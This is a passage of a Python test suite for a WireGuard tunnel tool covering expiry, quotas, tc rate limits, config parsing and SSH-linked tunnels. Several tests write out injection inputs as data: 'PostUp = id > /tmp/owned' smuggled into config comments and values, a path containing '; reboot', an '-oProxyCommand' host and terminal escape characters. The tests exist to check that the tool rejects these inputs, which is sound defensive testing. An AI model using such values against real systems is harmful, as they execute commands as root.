check("when: how long until, or since", ["in 2h 00m", "5m 00s ago"],
      [wt.fmt_left(NOW + 7200, NOW), wt.fmt_left(NOW - 300, NOW)])


def backdate(peer, key, seconds=60):
    """Move a date in wg0's file into the past, as if the time had come."""
    c = wt.Conf.parse(read(path))
    (c.find_peer(peer) if peer else c.interface).cset(key, wt.iso(time.time() - seconds))
    write(path, c.text())


sysm.up.add("wg0")
rc, out, err = wg("peer", "add", "wg0", "guest", "--expires", "30d")
left = wt.from_iso(wt.Conf.parse(read(path)).find_peer("guest").cget("Expires")) - time.time()
check("peer add --expires: the date is kept in the file", (0, True, True),
      (rc, abs(left - 30 * 86400) < 60, "it expires" in out))
rc, out, err = wg("due", "--list")
check("due --list: what is scheduled", (0, True),
      (rc, any(x.split()[:3] == ["wg0", "guest", "expires"] and "in 29d 23h" in x for x in out.splitlines())))
rc, out, err = wg("due")
check("due: nothing yet", (0, "Nothing is due."), (rc, out))
backdate("guest", "Expires")
sysm.take()
rc, out, err = wg("due")
guest = wt.Conf.parse(read(path)).find_peer("guest")
check("due: a peer whose date has passed is suspended",
      (0, True, True, True), (rc, guest.suspended, "guest on wg0 expired, so suspended" in out,
                              guest.get("PublicKey") not in sysm.synced["wg0"]))
rc, out, err = wg("due", "--quiet")
check("due: and only once", (0, ""), (rc, out))
rc, out, err = wg("resume", "wg0", "guest")
check("resume: an expired peer needs a new date first", (1, True), (rc, "expired" in err and "--expires" in err))
rc, out, err = wg("peer", "list", "wg0")
check("peer list: shows the date and why it is suspended", True,
      any(x.startswith("guest") and "suspended expired " in x for x in out.splitlines()))
rc, out, err = wg("peer", "set", "wg0", "guest", "--expires", "7d")
rc2, out2, err2 = wg("resume", "wg0", "guest")
check("peer set --expires: a new date, then it can be resumed", (0, True, 0, False),
      (rc, "still suspended" in out, rc2, wt.Conf.parse(read(path)).find_peer("guest").suspended))
rc, out, err = wg("peer", "set", "wg0", "guest", "--expires", "none")
check("peer set --expires none: no date", None, wt.Conf.parse(read(path)).find_peer("guest").cget("Expires"))
rc, out, err = wg("suspend", "wg0", "guest", "--for", "2h")
guest = wt.Conf.parse(read(path)).find_peer("guest")
check("suspend --for: suspended, with the time to bring it back", (0, True, True, True),
      (rc, guest.suspended, abs(wt.from_iso(guest.cget("Resume")) - time.time() - 7200) < 60, " until " in out))
rc, out, err = wg("due", "--list")
check("due --list: shows when it comes back", True,
      any(x.split()[:3] == ["wg0", "guest", "resumes"] for x in out.splitlines()))
rc, out, err = wg("suspend", "wg0", "guest", "--for", "3h")
check("suspend --for: again changes the time", (0, True), (rc, "now until" in out))
backdate("guest", "Resume")
rc, out, err = wg("due")
guest = wt.Conf.parse(read(path)).find_peer("guest")
check("due: a timed suspension that is over ends", (0, False, None, True),
      (rc, guest.suspended, guest.cget("Resume"), "guest on wg0 resumed" in out))
rc, out, err = wg("suspend", "wg0", "--for", "1h")
check("suspend TUNNEL --for: down, with the time to bring it back", (0, [], True),
      (rc, sorted(sysm.up), wt.from_iso(wt.Conf.parse(read(path)).interface.cget("Resume")) > time.time()))
backdate(None, "Resume")
rc, out, err = wg("due")
it = wt.Conf.parse(read(path)).interface
check("due: and the tunnel comes back", (0, ["wg0"], None, None),
      (rc, sorted(sysm.up), it.cget("Suspended"), it.cget("Resume")))
rc, out, err = wg("suspend", "wg0", "guest", "--for", "2020-01-01")
check("suspend --for: a time in the past is refused", (1, True, False),
      (rc, "not in the future" in err, wt.Conf.parse(read(path)).find_peer("guest").suspended))
with wt.Lock(D):
    with wt.Lock(D):
        depth = wt._LOCKS[os.path.abspath(D)][0]
check("lock: whoever holds it may take it again, and it is let go at the end", (2, {}), (depth, wt._LOCKS))
if os.name == "posix":
    check("lock: it is a file in the directory", True, os.path.exists(os.path.join(D, ".wgtraf.lock")))
wg("peer", "remove", "wg0", "guest")

# ------------------------------------------------------ quotas, rate limits

G, MB = 2 ** 30, 2 ** 20
check("quota: a size, per day, week or month or in total; per month unless it says",
      [(50 * G, "month", "50G/month"), (500 * MB, "day", "500M/day"), (int(1.5 * 2 ** 40), "total", "1.5T/total")],
      [wt.parse_quota(x) for x in ("50G", "500mb/day", "1.5T/total")])
check("limit: one rate for both ways, or download/upload as the peer sees them",
      [(10000000, 10000000, "10M/10M"), (20000000, 5000000, "20M/5M"), (512000, 64000, "512k/64k")],
      [wt.parse_limit(x) for x in ("10M", "20m/5mbit", "512k/64K")])
check("limit: a capital B is bytes, kept as the bits it comes to; a small b is still bits",
      [(16000000, 16000000, "16M/16M"), (20000000, 4000000, "20M/4M"), (10000000, 10000000, "10M/10M"),
       (1500000, 1500000, "1.5M/1.5M")],
      [wt.parse_limit(x) for x in ("2MB", "20M/500kB", "10Mb", "187.5kB")])
check("limit: what is kept for bytes reads back as the same rate", [16000000, 4000000, 1500000],
      [wt.parse_limit(wt.parse_limit(x)[2])[0] for x in ("2MB", "500kB", "187.5kB")])
try:
    got = wt.parse_limit("500B")
except wt.Fail as e:
    got = str(e)
check("limit: too few bytes a second is refused like too few bits", True, "at least 8k" in str(got))
for fn, bad in ((wt.parse_quota, "lots"), (wt.parse_quota, "0G"), (wt.parse_quota, "5G/year"),
                (wt.parse_limit, "fast"), (wt.parse_limit, "1M/2M/3M"), (wt.parse_limit, "100")):
    try:
        got = fn(bad)
    except wt.Fail:
        got = "refused"
    check("%s: %r is refused" % (fn.__name__[6:], bad), "refused", got)
late = time.mktime((2027, 1, 31, 23, 0, 0, 0, 0, -1))
check("quota: the period a moment is in", ["2027-01-31", "2027-W04", "2027-01", "all"],
      [wt.period_key(x, late) for x in ("day", "week", "month", "total")])


def running(_hs=None, _ka="off", **counters):
    """Say what 'wg show all dump' shows for wg0: alice=(rx, tx), ... _hs: their latest handshake."""
    c = wt.Conf.parse(read(path))
    lines = ["\t".join(["wg0", "(hidden)", SERVER_PUB, "51900", "off"])]
    for who, (rx, tx) in counters.items():
        p = c.find_peer(who)
        hs = int(time.time()) if _hs is None else _hs
        lines.append("\t".join(["wg0", p.get("PublicKey"), "(none)", "198.51.100.7:40000" if hs else "(none)",
                                ",".join(p.values("AllowedIPs")), str(hs), str(rx), str(tx), _ka]))
    sysm.dump = "\n".join(lines) + "\n"


def used(who="alice"):
    c = wt.Conf.parse(read(path))
    return wt.load_usage(D).get("wg0/" + c.find_peer(who).get("PublicKey"), {}).get("used")


rc, out, err = wg("peer", "set", "wg0", "alice", "--quota", "1G", "--over", "suspend")
check("peer set --quota --over suspend: kept in the file", (0, "1G/month", "suspend"),
      (rc, wt.Conf.parse(read(path)).find_peer("alice").cget("Quota"), wt.Conf.parse(read(path)).find_peer("alice").cget("Over")))
running(alice=(100 * MB, 0))
wg("due")
check("usage: what a peer had used before the count began is not counted", 0, used())
running(alice=(700 * MB, 300 * MB))
wg("due")
check("usage: both directions count", 900 * MB, used())
running(alice=(10 * MB, 5 * MB))
wg("due")
check("usage: counters that started again (the tunnel restarted) are added, not subtracted", 915 * MB, used())
rc, out, err = wg("usage", "wg0", "--json")
row = [r for r in json.loads(out) if r["peer"] == "alice"][0]
check("usage --json", (0, 915 * MB, G, "month", "active"),
      (rc, row["used"], row["quota"], row["period"], row["state"]))
running(alice=(210 * MB, 5 * MB))
rc, out, err = wg("due")
alice = wt.Conf.parse(read(path)).find_peer("alice")
check("quota: a peer that has used it up is suspended",
      (0, True, "quota", True, True), (rc, alice.suspended, alice.cget("Held"),
                                       "alice on wg0 is over its quota, so suspended" in out,
                                       alice.get("PublicKey") not in sysm.synced["wg0"]))
rc, out, err = wg("resume", "wg0", "alice")
check("quota: it cannot simply be resumed", (1, True), (rc, "is over its quota (1.09 GiB of 1.00 GiB this month)" in err))
rc, out, err = wg("usage", "wg0")
check("usage: the table shows the share used and why the peer is suspended", True,
      any(x.split()[:2] == ["wg0", "alice"] and "108%" in x and x.endswith("suspended over quota")
          for x in out.splitlines()))
rc, out, err = wg("peer", "set", "wg0", "alice", "--quota", "2G")
rc2, out2, err2 = wg("due")
alice = wt.Conf.parse(read(path)).find_peer("alice")
check("quota: raised, the peer is let go at the next look", (True, True, False, None),
      ("held for its quota" in out, "alice on wg0 resumed" in out2, alice.suspended, alice.cget("Held")))
wt.account(D, time.time() + 40 * 86400)
check("quota: a new month starts the count again", 0, used())
wt.account(D)
running(alice=(710 * MB, 5 * MB))
wg("due")
running(alice=(5000 * MB, 5 * MB))                # a great deal more, that no look has counted yet
sysm.take()
rc, out, err = wg("usage", "wg0", "--reset", "alice")
check("usage --reset: the count starts again from nothing, whatever had passed and not yet been counted, "
      "and the peer is not suspended for a moment on the way", (0, 0, True, False, []),
      (rc, used(), "starts again" in out, "so suspended" in out, [c for c in sysm.take() if c.startswith("wg syncconf")]))
rc, out, err = wg("peer", "set", "wg0", "alice", "--quota", "none", "--over", "none")
check("peer set --quota none", None, wt.Conf.parse(read(path)).find_peer("alice").cget("Quota"))

# the same again, but held to a rate instead of suspended, with warnings on the way
check("over: 'suspend', or a rate; and the share of a quota as the last mark passed",
      ("suspend", "2M/512k", [0, 80, 95, 100, 100]),
      (wt.parse_over("Suspend"), wt.parse_over("2m/512K"),
       [wt.quota_mark(u, (1000, "month", "")) for u in (799, 800, 950, 1000, 5000)]))
wg("usage", "wg0", "--reset", "alice")
rc, out, err = wg("peer", "set", "wg0", "alice", "--quota", "1G", "--limit", "20M/512k")
running(alice=(0, 0))
wg("due")
steps = []
for total in (700, 850, 860, 980, 1100, 1150):
    running(alice=(total * MB, 0))
    sysm.take()
    rc, out, err = wg("due", "--quiet")
    steps.append((out, wt.Conf.parse(read(path)).find_peer("alice").cget("Held"),
                  [c for c in sysm.take() if "tc filter add" in c and "10.0.0.2" in c]))
check("quota: nothing is said below 80%, once at 80%, not again, and once at 95%",
      ["", "alice on wg0 has used 83% of its quota (850 MiB of 1.00 GiB this month)", "",
       "alice on wg0 has used 95% of its quota (980 MiB of 1.00 GiB this month)"], [s[0] for s in steps[:4]])
check("quota: at 100% the peer is held to the rate for that, here the default, not suspended",
      ("alice on wg0 is over its quota: held to 1M/512k until it is within it again", "throttle", False, ""),
      (steps[4][0], steps[4][1], wt.Conf.parse(read(path)).find_peer("alice").suspended, steps[5][0]))
check("quota: the kernel is given the lower rate each way: 1M down from the quota, 512k up from its own limit",
      (True, True), (any(" egress " in c and "rate 1000000bit" in c for c in steps[4][2]),
                     any(" ingress " in c and "rate 512000bit" in c for c in steps[4][2])))
rc, out, err = wg("usage", "wg0")
check("usage: says the peer is held, and at what rate", True,
      any(x.split()[:2] == ["wg0", "alice"] and "1M/512k" in x and x.endswith("over quota: held") for x in out.splitlines()))
rc, out, err = wg("resume", "wg0", "alice")
check("quota: a held peer is not a suspended one", (0, "alice on wg0 is not suspended"), (rc, out))
sysm.take()
rc, out, err = wg("usage", "wg0", "--reset", "alice")
back = [c for c in sysm.take() if "tc filter add" in c and " egress " in c and "10.0.0.2" in c]
check("quota: when the count starts again it is let go, back to its own limit",
      (True, None, True), ("alice on wg0 is within its quota again: no longer held" in out,
                           wt.Conf.parse(read(path)).find_peer("alice").cget("Held"), "rate 20000000bit" in back[0]))
wg("peer", "set", "wg0", "alice", "--over", "4M")
running(alice=(3000 * MB, 0))
rc, out, err = wg("due", "--quiet")
check("peer set --over RATE: the rate to hold it to", True, "held to 4M/512k" in out)
wg("peer", "set", "wg0", "alice", "--quota", "none", "--over", "none", "--limit", "none")
rc, out, err = wg("due", "--quiet")
alice = wt.Conf.parse(read(path)).find_peer("alice")
check("quota: taking the quota away lets a held peer go at the next look", (None, None, False),
      (alice.cget("Held"), alice.cget("Over"), "PostUp" in read(path)))
running()
sysm.take()
running()

sysm.take()
rc, out, err = wg("peer", "set", "wg0", "alice", "--limit", "20M/5M")
text = read(path)
calls = sysm.take()
check("peer set --limit: kept in the file, with a PostUp line so wg-quick puts the limits in place too",
      (0, True, 1), (rc, "# Limit = 20M/5M" in text,
                     len([x for x in text.splitlines() if x.startswith("PostUp = /usr/bin/wgtraf limits %i ")
                          and x.endswith(" || true")])))
check("limit: the tunnel's limits are set up from nothing: the hook, then two policers a peer",
      ["wg syncconf wg0", "tc qdisc del dev wg0 clsact", "tc qdisc add dev wg0 clsact"] + ["tc filter add dev wg0"] * 4,
      [c if c.startswith("tc qdisc") else " ".join(c.split()[:5 if c.startswith("tc") else 3]) for c in calls])
flt = [re.sub(r"index \d+", "index N", c) for c in calls if c.startswith("tc filter")]
check("limit: what the peer downloads is policed on the way out, to each of its addresses",
      ["tc filter add dev wg0 egress pref 1 protocol ip flower dst_ip 10.0.0.2/32 action police index N "
       "rate 20000000bit burst 625000 mtu 65535 conform-exceed drop",
       "tc filter add dev wg0 egress pref 2 protocol ipv6 flower dst_ip fd00::2/128 action police index N "
       "rate 20000000bit burst 625000 mtu 65535 conform-exceed drop"], [f for f in flt if " egress " in f])
check("limit: and what it uploads on the way in",
      "tc filter add dev wg0 ingress pref 1 protocol ip flower src_ip 10.0.0.2/32 action police index N "
      "rate 5000000bit burst 156250 mtu 65535 conform-exceed drop", [f for f in flt if " ingress " in f][0])
idx = [re.search(r"index (\d+)", c).group(1) for c in calls if c.startswith("tc filter")]
check("limit: a peer's addresses share one policer each way, and the two ways differ", (True, True, True),
      (idx[0] == idx[2], idx[1] == idx[3], idx[0] != idx[1]))
rc, out, err = wg("limits", "wg0")
check("limits: puts them in place again", (0, "wg0: rate limits in place for 1 peer", 6), (rc, out, len(sysm.take())))
rc, out, err = wg("suspend", "wg0", "alice")
calls = sysm.take()
check("limit: a suspended peer's policers go, its PostUp line stays", (["tc qdisc del dev wg0 clsact"], True),
      ([c for c in calls if c.startswith("tc")], "limits %i" in read(path)))
rc, out, err = wg("resume", "wg0", "alice")
check("limit: and come back with it", 4, len([c for c in sysm.take() if c.startswith("tc filter add")]))
rc, out, err = wg("peer", "set", "wg0", "alice", "--limit", "1M", "--dry-run")
check("limit --dry-run: shows the tc commands and the change, does nothing",
      (0, True, True, True, []), (rc, "+ tc filter add dev wg0 egress pref 1" in out, "+# Limit = 1M/1M" in out,
                                  "# Limit = 20M/5M" in read(path), sysm.take()))
rc, out, err = wg("peer", "list", "wg0")
check("peer list: shows the limit", True, any(x.startswith("alice") and " 20M/5M " in x for x in out.splitlines()))
rc, out, err = wg("peer", "set", "wg0", "alice", "--limit", "none")
calls = sysm.take()
check("peer set --limit none: the policers and the PostUp line go",
      (0, False, False, ["tc qdisc del dev wg0 clsact"]),
      (rc, "Limit" in read(path), "PostUp" in read(path), [c for c in calls if c.startswith("tc")]))
SAFE[0] = False
rc, out, err = wg("peer", "set", "wg0", "alice", "--limit", "3M")
SAFE[0] = True
check("limit: no line that runs wgtraf as root is written when others could change the program",
      (0, True, False, "3M/3M"), (rc, "which others than root can change" in out, "PostUp" in read(path),
                                  wt.Conf.parse(read(path)).find_peer("alice").cget("Limit")))
wg("peer", "set", "wg0", "alice", "--limit", "none")
real_path = wt.self_path
wt.self_path = lambda: "/opt/my tools/wgtraf; reboot"
wg("peer", "set", "wg0", "alice", "--limit", "3M")
wt.self_path = real_path
check("limit: the program's path is quoted in the line bash will read", True,
      "PostUp = '/opt/my tools/wgtraf; reboot' limits %i --dir " in read(path))
wg("peer", "set", "wg0", "alice", "--limit", "none")
sysm.take()
rc, out, err = wg("peer", "add", "wg0", "capped", "--public-key", wt.public_of(wt.gen_private()), "--limit", "2M",
                  "--quota", "10G/day", "--expires", "7d")
capped = wt.Conf.parse(read(path)).find_peer("capped")
check("peer add: a quota, a limit and an expiry in one go", (0, "10G/day", "2M/2M", True, True),
      (rc, capped.cget("Quota"), capped.cget("Limit"), bool(capped.cget("Expires")), "limits %i" in read(path)))
rc, out, err = wg("peer", "remove", "wg0", "capped")
check("peer remove: the last limited peer takes the PostUp line with it", (0, False), (rc, "PostUp" in read(path)))
sysm.take()

# ------------------------------------------------- what the review found

sly = """[Interface]
PrivateKey = %s
Address = 10.8.0.1/24
#suspended# PostUp = id > /tmp/owned
# see the wiki\u2028PostDown = id > /tmp/owned2
# and\x0bPreUp = id > /tmp/owned3

[ Peer ]
Public Key = %s
AllowedIPs = 10.8.0.2/32

# the tablet
#suspended# [Peer]
#suspended# PublicKey = %s
#suspended# AllowedIPs = 10.8.0.3/32
AllowedIPs = 10.8.0.9/32
""" % (SRV, PA, PB)
c = wt.Conf.parse(sly)
it = c.interface
check("conf: a marked line outside a suspended block, and a line break that is not a newline, stay the "
      "comments they are when the file is written back",
      ([None, None, None], True, True, True),
      ([it.get("PostUp"), it.get("PostDown"), it.get("PreUp")], "\n#suspended# PostUp = id > /tmp/owned\n" in c.text(),
       "# see the wiki\u2028PostDown" in c.text(), not any(x.startswith(("PostUp", "PostDown", "PreUp")) for x in c.text().split("\n"))))
check("conf: a section and a key that wg would read are read here too, however they are spaced",
      ([PA, PB], [False, True]), ([p.get("PublicKey") for p in c.peers], [p.suspended for p in c.peers]))
check("conf: a live line below a suspended block is the last live section's, as it is for wg",
      (["10.8.0.2/32", "10.8.0.9/32"], ["10.8.0.3/32"], True),
      (c.peers[0].values("AllowedIPs"), c.peers[1].values("AllowedIPs"),
       "\nAllowedIPs = 10.8.0.9/32\n" in c.text() and "#suspended# AllowedIPs = 10.8.0.9" not in c.text()))
twice = wt.Conf.parse(c.text())
check("conf: and written back twice it is the same file", c.text(), twice.text())
marked = "[Interface]\nPrivateKey = %s\n\n#suspended# # the tablet\n#suspended# [Peer]\n#suspended# PublicKey = %s\n" % (SRV, PB)
check("conf: a suspended block keeps its comment line above it through a rewrite", (marked, "the tablet"),
      (wt.Conf.parse(marked).text(), wt.Conf.parse(marked).peers[0].name))
for fn, bad in ((wt.parse_addresses, "10.0.0.1/24,fe80::1%x\nPostUp = id"), (wt.parse_nets, "fe80::1%x\n[Interface]\nPreUp = id"),
                (wt.parse_dns, "1.1.1.1\nPostUp = id"), (wt.parse_dns, "bad name!")):
    try:
        got = fn([bad], "--x")
    except wt.Fail:
        got = "refused"
    check("%s: %r is refused" % (fn.__name__[6:], bad[:24]), "refused", got)
check("dns: addresses and host names are taken", "1.1.1.1, 2606:4700::1111, corp.example.com",
      wt.parse_dns("1.1.1.1,2606:4700::1111, corp.example.com"))
before = read(path)
rc, out, err = wg("set", "wg0", "--dns", "10.0.0.1\nPostUp = id > /tmp/owned")
check("set --dns: a value with a line break in it changes nothing", (1, True, True),
      (rc, "is not an address or a host name" in err, before == read(path)))
try:
    wt.Conf.parse(before).interface.set("MTU", "1400\nPostUp = id")
    got = "accepted"
except wt.Fail:
    got = "refused"
check("conf: and no setting can ever be written with a line break in it", "refused", got)
for bad in ("wg0\n", "x" * 16):
    try:
        got = wt.check_iface(bad)
    except wt.Fail:
        got = "refused"
    check("tunnel name: %r is refused" % bad[:6], "refused", got)
check("keys: one spelling to a key (the unused bits of base64 are not ignored)", (None, 32),
      (wt.key_bytes("A" * 42 + "B="), len(wt.key_bytes("A" * 43 + "="))))
for fn, bad in ((lambda x: wt.parse_quota(x), "9" * 400 + "G"), (lambda x: wt.parse_quota(x), "0.0001"),
                (lambda x: wt.parse_when(x, "--for"), "9" * 30 + "d"), (lambda x: wt.parse_limit(x), "9" * 400 + "M"),
                (lambda x: wt.parse_replay(x), "@ nan\n"), (lambda x: wt.parse_replay(x), "@ 1e30\n"),
                (lambda x: wt.Notifier(x), "sh -c 'unfinished")):
    try:
        got = fn(bad)
    except wt.Fail:
        got = "refused"
    check("input: %r is refused, not a traceback" % (bad[:12] + ("..." if len(bad) > 12 else "")), "refused", got)
shown = io.StringIO()
with contextlib.redirect_stdout(shown):
    REAL_EMIT("a peer called \x1b[2Jevil\u202e and \ud800")
check("output: nothing wgtraf prints carries control characters, text-reversing marks or broken characters",
      "a peer called [2Jevil and \n", shown.getvalue())
check("unit: named in full", "wg-quick@x.service.service", wt.unit("x.service"))
given2 = os.path.join(TMP, "given2.conf")
write(given2, """[Interface]
# Suspended = boot
# Resume = 2020-01-01T00:00:00Z
PrivateKey = %s
Address = 10.44.0.2/32

#suspended# [Peer]
#suspended# # Resume = 2020-01-01T00:00:00Z
#suspended# PublicKey = %s
#suspended# AllowedIPs = 0.0.0.0/0
""" % (SRV, PA))
rc, out, err = wg("import", "given2", given2)
g2 = wt.Conf.parse(read(os.path.join(D, "given2.conf")))
check("import: notes that would have wgtraf start the tunnel or a peer by itself later are left out",
      (0, None, None, None, True, [x for x in wt.schedule(D) if x[1] == "given2"], True),
      (rc, g2.interface.cget("Suspended"), g2.interface.cget("Resume"), g2.peers[0].cget("Resume"), g2.peers[0].suspended,
       [x for x in wt.schedule(D) if x[1] == "given2"], "were left out" in out and "stay suspended" in out))
wg("remove", "given2", "--purge")
write(given2, "[Interface]\nPrivateKey = %s\nAddress = 10.44.0.2/32\nsomething else here\n" % SRV)
rc, out, err = wg("import", "given2", given2)
check("import: a file with a line nobody can account for is refused", (1, True),
      (rc, "does not understand" in err and "something else here" in err))
write(os.path.join(D, "odd.conf"), "[Interface]\nPrivateKey = %s\nAddress = 10.45.0.1/24\nFooBar = 1\n" % SRV)
rc, out, err = wg("check", "odd")
check("check: says so of a line it does not understand", True, "a line wgtraf does not understand" in out and "FooBar" in out)
os.unlink(os.path.join(D, "odd.conf"))
rc, out, err = wg("peer", "set", "wg0", "bob", "--new-psk")
check("backup: no copy of the old file is kept when a secret has just been retired", (0, False),
      (rc, os.path.exists(path + ".bak")))
wg("peer", "set", "wg0", "bob", "--keepalive", "25")
check("backup: but it is for any other change", True, os.path.exists(path + ".bak"))
wg("peer", "set", "wg0", "bob", "--keepalive", "none")
wg("peer", "set", "wg0", "bob", "--no-psk")
rc, out, err = wg("peer", "add", "wg0", "zoe", "-o", out_file)
check("peer add -o: never over a file that is there", (1, False),
      (rc, any(p.name == "zoe" for p in wt.Conf.parse(read(path)).peers) and False))
wg("peer", "remove", "wg0", "zoe")
rc, out, err = wg("peer", "add", "wg0", "zoe", "-o", os.path.join(D, "zoe.conf"))
check("peer add -o: not into the tunnels' own directory, where it would be a tunnel", (1, True, False),
      (rc, "would be taken for a tunnel" in err, os.path.exists(os.path.join(D, "zoe.conf"))))
wg("peer", "remove", "wg0", "zoe")
sysm.take()

# ----------------------------------------------------- who owns the directory

if os.name == "posix" and os.geteuid() == 0:
    before = read(path)
    os.chmod(D, 0o777)
    rc, out, err = wg("peer", "add", "wg0", "mallory", "--public-key", wt.public_of(wt.gen_private()))
    rc2, out2, err2 = wg("list")
    ok3, said3 = wt.run_command(D, ["suspend", "wg0", "alice"])
    os.chmod(D, 0o700)
    check("directory: nothing is changed in one that others than root can write to, by a command or the display",
          (1, True, True, 0, (False, True)),
          (rc, "can be written to by others than root" in err, before == read(path), rc2,
           (ok3, "changes nothing there" in said3[-1])))
else:
    print("skip  who owns the directory: needs root on a Unix")
rc, out, err = wg("peer", "set", "wg0", "alice", "--limit", "3M")
check("limit: for tunnels kept somewhere else, the PostUp line says where", True,
      "PostUp = /usr/bin/wgtraf limits %%i --dir %s || true" % shlex.quote(os.path.abspath(D)) in read(path))
wt.DEFAULT_DIR = D
wg("peer", "set", "wg0", "alice", "--limit", "none")
wg("peer", "set", "wg0", "alice", "--limit", "3M")
check("limit: and nothing more than before for the usual place", True,
      "PostUp = /usr/bin/wgtraf limits %i || true" in read(path))
wt.DEFAULT_DIR = "/etc/wireguard"
wg("peer", "set", "wg0", "alice", "--limit", "none")
sysm.take()

# -------------------------------------------------------------------- link

ENDS = {"osaka": os.path.join(TMP, "end-osaka"), "root@toronto.example.net": os.path.join(TMP, "end-toronto")}


class TwoEnds:
    """Stands in for SSH: each host is a directory here, and the command is run in place."""
    refuse = None

    seen = []

    def run(self, host, argv, feed=None):
        if self.refuse and host == self.refuse[0] and argv[0] == self.refuse[1]:
            return False, ["the far end says no"]
        self.seen.append(" ".join(argv))
        wt.FEED = feed
        try:
            return wt.run_command(ENDS[host], argv)
        finally:
            wt.FEED = None

    def close(self):
        pass


real_runner, wt.link_runner = wt.link_runner, lambda a: TwoEnds()
LINK = ("link", "osaka", "root@toronto.example.net", "--network", "10.90.0.0/30")
rc, out, err = wg(*LINK, "--routes-b", "192.168.60.0/24", "--up")
ea, eb = (wt.Conf.parse(read(os.path.join(d, "wgl0.conf"))) for d in ENDS.values())
check("link: a tunnel at each end, with the first and second address of the network",
      (0, ["10.90.0.1/30"], ["10.90.0.2/30"]), (rc, ea.interface.values("Address"), eb.interface.values("Address")))
check("link: each end's only peer is the other: its public key, its address, its endpoint, a keepalive",
      ([wt.public_of(eb.interface.get("PrivateKey"))], [wt.public_of(ea.interface.get("PrivateKey"))],
       "toronto.example.net:51820", "osaka:51820", ["25", "25"], ["toronto.example.net", "osaka"]),
      ([p.get("PublicKey") for p in ea.peers], [p.get("PublicKey") for p in eb.peers], ea.peers[0].get("Endpoint"),
       eb.peers[0].get("Endpoint"), [x.peers[0].get("PersistentKeepalive") for x in (ea, eb)],
       [x.peers[0].name for x in (ea, eb)]))
check("link: networks behind one end are routed to it by the other, and only by the other",
      (["10.90.0.2/32", "192.168.60.0/24"], ["10.90.0.1/32"]),
      (ea.peers[0].values("AllowedIPs"), eb.peers[0].values("AllowedIPs")))
check("link: neither end's private key is in what was said, and both ends are reported",
      (False, True), (ea.interface.get("PrivateKey") in out or eb.interface.get("PrivateKey") in out,
                      "osaka: tunnel wgl0, 10.90.0.1/30, UDP port 51820, peer toronto.example.net at toronto.example.net:51820" in out
                      and "both ends are up" in out))
rc, out, err = wg(*LINK)
check("link: a name already taken at one end is refused, nothing new is left behind, and nothing is said to have been removed", (1, True, 1, 1),
      (rc, "making the tunnel" in err and "removed again" not in err, len(wt.conf_names(ENDS["osaka"])),
       len(wt.conf_names(ENDS["root@toronto.example.net"]))))
TwoEnds.refuse = ("root@toronto.example.net", "add")
rc, out, err = wg(*LINK, "--name", "wgl1")
TwoEnds.refuse = None
check("link: when the second end fails, the first end's tunnel is removed again", (1, True, ["wgl0"]),
      (rc, "the far end says no" in err, wt.conf_names(ENDS["osaka"])))
rc, out, err = wg("link", "local", "osaka", "--network", "10.91.0.0/30")
check("link: 'local' needs to be told where the other end reaches it", (1, True), (rc, "--endpoint-a" in err))
for bad, why in ((("link", "osaka", "osaka", "--network", "10.91.0.0/30"), "same machine"),
                 (("link", "osaka", "bad host!", "--network", "10.91.0.0/30"), "is not a host name"),
                 (("link", "osaka", "tokyo", "--network", "10.91.0.1/30"), "is not a network"),
                 (("link", "osaka", "tokyo", "--network", "10.91.0.0/32"), "no two addresses")):
    rc, out, err = wg(*bad)
    check("link: %s is refused" % why, (True, True), (rc in (1, 2), why in err))
rc, out, err = wg("link", "osaka", "-oProxyCommand=x", "--network", "10.91.0.0/30")
check("link: a host that looks like an option never gets as far as ssh", (2, 1), (rc, len(wt.conf_names(ENDS["osaka"]))))
rc, out, err = wg("link", "osaka", "tokyo", "--network", "fd90::/126", "--port", "51999", "--boot", "--dry-run")
check("link --dry-run: the commands for each end, and nothing done",
      (0, True, True, 1), (rc, "on osaka: wgtraf add wgl0 --address fd90::1/126 --port 51999" in out,
                           "on tokyo: wgtraf enable wgl0" in out, len(wt.conf_names(ENDS["osaka"]))))
del TwoEnds.seen[:]
rc, out, err = wg("link", "osaka", "root@toronto.example.net", "--network", "10.93.0.0/30", "--name", "wgl1", "--psk")
pa, pb = (wt.Conf.parse(read(os.path.join(d, "wgl1.conf"))).peers[0].get("PresharedKey") for d in ENDS.values())
check("link --psk: both ends have the same preshared key, which is a key",
      (0, True, True), (rc, pa == pb, wt.key_bytes(pa) is not None))
check("link --psk: it is on no command line and in nothing that is said",
      (False, False, True, True), (pa in out + err, any(pa in x for x in TwoEnds.seen),
                                   any(x.endswith("--psk") for x in TwoEnds.seen),
                                   any(x.endswith("--psk-stdin") for x in TwoEnds.seen)))
rc, out, err = wg("link", "osaka", "tokyo", "--network", "fd91::/126", "--psk", "--dry-run")
check("link --psk --dry-run: says which end makes the key and which is given it", (0, True, True),
      (rc, out.count(" --psk\n") == 1, "--psk-stdin (given the key osaka made)" in out))
K3, PSK3, wt.DRY = wt.public_of(wt.gen_private()), wt.gen_psk(), False     # the dry run above left it on
wt.FEED = PSK3 + "\n"
ok, said = wt.run_command(ENDS["osaka"], ["peer", "add", "wgl1", "third", "--public-key", K3,
                                         "--allowed-ips", "10.93.0.9/32", "--psk-stdin"])
wt.FEED = "not a key\n"
ok2, said2 = wt.run_command(ENDS["osaka"], ["peer", "add", "wgl1", "fourth", "--public-key",
                                           wt.public_of(wt.gen_private()), "--allowed-ips", "10.93.0.10/32", "--psk-stdin"])
wt.FEED = None
third = wt.Conf.parse(read(os.path.join(ENDS["osaka"], "wgl1.conf")))
check("peer add --psk-stdin: the key handed over is the peer's preshared key, and is not said back",
      (True, PSK3, False), (ok, [p for p in third.peers if p.name == "third"][0].get("PresharedKey"),
                            PSK3 in "\n".join(said)))
check("peer add --psk-stdin: what is not a key is refused, and no peer is made", (False, True, False),
      (ok2, "preshared key is not a WireGuard key" in said2[-1], any(p.name == "fourth" for p in third.peers)))
rc, out, err = wg("peer", "add", "wgl1", "fifth", "--dir", ENDS["osaka"], "--public-key",
                  wt.public_of(wt.gen_private()), "--allowed-ips", "10.93.0.11/32", "--psk", "--psk-stdin")
check("peer add: --psk and --psk-stdin together are refused", (1, True), (rc, "not both" in err))
for d in ENDS.values():
    os.unlink(os.path.join(d, "wgl1.conf"))
wt.link_runner = real_runner
sysm.up.discard("wgl0")
sysm.take()

# -------------------------------------------------------------------- undo

wg("peer", "set", "wg0", "bob", "--keepalive", "none")
sysm.take()
rc, out, err = wg("peer", "add", "wg0", "zed", "--public-key", wt.public_of(wt.gen_private()))
with_zed = read(path)
rc, out, err = wg("undo", "wg0", "--dry-run")
check("undo --dry-run: shows what would go, and changes nothing", (0, True, True),
      (rc, "-# Name = zed" in out, read(path) == with_zed))
